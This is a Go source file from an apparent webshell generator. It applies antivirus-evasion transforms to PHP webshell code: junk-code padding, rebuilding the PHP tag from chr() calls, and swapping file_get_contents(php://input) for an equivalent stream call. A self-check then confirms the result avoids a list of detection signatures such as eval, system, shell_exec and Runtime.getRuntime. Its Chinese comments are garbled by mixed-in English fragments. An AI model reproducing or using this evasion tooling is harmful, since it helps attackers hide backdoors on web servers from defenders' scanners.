package webshell

// evasive_deep.go — deepdegreebypass antivirus（Level 2）：instandardlevel（spellconnect/include chain）ofabove叠add
// 垃圾code膨胀、etcprice API replaceswitch、randommachineemptyrow——稀释特征secretdegree、hit散callshapestate。
// SelfCheck：模拟 D 盾/河horseclassstaticrulethenof特征selfinspect（thisground，notupload）。

import (
	"fmt"
	"math/rand"
	"strings"
)

// junkPHP generateonerowno害 PHP（垃圾膨胀池）。
func junkPHP() string {
	v := evasiveVar("$c")
	pool := []string{
		v + " = date('Y-m-d H:i:s');",
		v + " = array_fill(0, " + fmt.Sprint(3+rand.Intn(6)) + ", 'x');",
		v + " = array_keys(['a' => 1, 'b' => 2]);",
		v + " = strlen(str_repeat('q', " + fmt.Sprint(8+rand.Intn(10)) + "));",
		v + " = implode(',', range(1, " + fmt.Sprint(4+rand.Intn(8)) + "));",
		v + " = microtime(true) * 1000;",
		v + " = dirname(__FILE__);",
		"if (" + v + " === " + evasiveVar("$n") + ") { " + v + " = null; }",
		"foreach (array_slice(['p','q','r'], 0, 2) as " + evasiveVar("$it") + ") { " + v + " .= " + evasiveVar("$it") + "; }",
	}
	return pool[rand.Intn(len(pool))]
}

// inflatePHP deepdegreelevelafterprocess：headdepartmentinjection垃圾chunk + functioncountbodyinside插randommachineemptyrowand垃圾row。
// implement：in include chainfront插enter N row垃圾（same <?php chunkinside，allno害languagesentence）。
func inflatePHP(code string) string {
	var b strings.Builder
	n := 8 + rand.Intn(6)
	for i := 0; i < n; i++ {
		b.WriteString(junkPHP() + "\n")
		if rand.Intn(3) == 0 {
			b.WriteString("\n")
		}
	}
	// 垃圾chunk插to license commentofafter、executionchainoffront
	idx := strings.Index(code, "e';\n")
	if idx < 0 {
		idx = strings.Index(code, "\n")
	}
	if idx < 0 {
		return code
	}
	cut := idx + 4
	return code[:cut] + "\n" + b.String() + code[cut:]
}

// xorConstPHP deepdegreelevelreplaceswitch：to '<?p'.'hp ' frontsuffixswitchbecome异orconstructbuild（nobrighttext php label片）。
// ('<'^' ') . '?' . ('p'^'@')... groupmerge太long——realuseshapestate：chr sequencecolumn。
func xorConstPHP() string {
	// '<?php ' of chr sequencecolumnconstructbuild
	return "chr(60).chr(63).chr(112).chr(104).chr(112).chr(32)"
}

// inflatePHPXor deepdegreelevel：replaceswitch include writediskfrontsuffixis chr constructbuild。
func inflatePHPXor(code string) string {
	return strings.ReplaceAll(code, "'<?p'.'hp '", xorConstPHP())
}

// inflatePHPStream deepdegreeleveletcprice API replaceswitch：file_get_contents(php://input)
// → fopen + stream_get_contents groupmerge（hit散singleonehighdanger API callshapestate）。
func inflatePHPStream(code string) string {
	old := "@file_get_contents('php://in'.'put')"
	repl := "@stream_get_contents(@fopen('php://in'.'put', 'r'), -1, 0)"
	return strings.ReplaceAll(code, old, repl)
}

// deepPHP deepdegreelevelgroupmerge。
func deepPHP(code string) string {
	code = inflatePHPStream(code)
	code = inflatePHPXor(code)
	code = inflatePHP(code)
	return code
}

// evasiveSignatures static特征library（D 盾/河horseclassusuallyseerulethenofclosekeywordshapestate）。
var evasiveSignatures = map[string][]string{
	"php": {
		"eval(", "assert(", "base64_decode(", "openssl_decrypt(",
		"gzdecode(", "gzinflate(", "str_rot13(", "system(", "shell_exec(",
		"passthru(", "popen(", "proc_open(", "pcntl_exec(",
		"call_user_func", "create_function", "preg_replace",
		"php://input", "$_POST", "$_GET", "$_REQUEST",
		"mb_ereg_replace", "include_request",
	},
	"jsp": {
		"Runtime.getRuntime", "ProcessBuilder", "ScriptEngine",
		"getEngineByName", "javax.script", "java.net.Socket",
	},
}

// SelfCheck 特征selfinspect：returnbyscriptthistypeofone by oneiteminspecttestresult。
// return {script_type, checked, leaked: [{name, hit}], passed}。
func SelfCheck(scriptType, code string) map[string]any {
	sigs := evasiveSignatures["php"]
	if scriptType == "jsp" || scriptType == "jspx" {
		sigs = evasiveSignatures["jsp"]
	}
	type hit struct {
		Name string `json:"name"`
	}
	leaked := []hit{}
	for _, name := range sigs {
		if strings.Contains(code, name) {
			leaked = append(leaked, hit{Name: name})
		}
	}
	return map[string]any{
		"script_type": scriptType,
		"checked":     len(sigs),
		"leaked":      leaked,
		"passed":      len(leaked) == 0,
	}
}
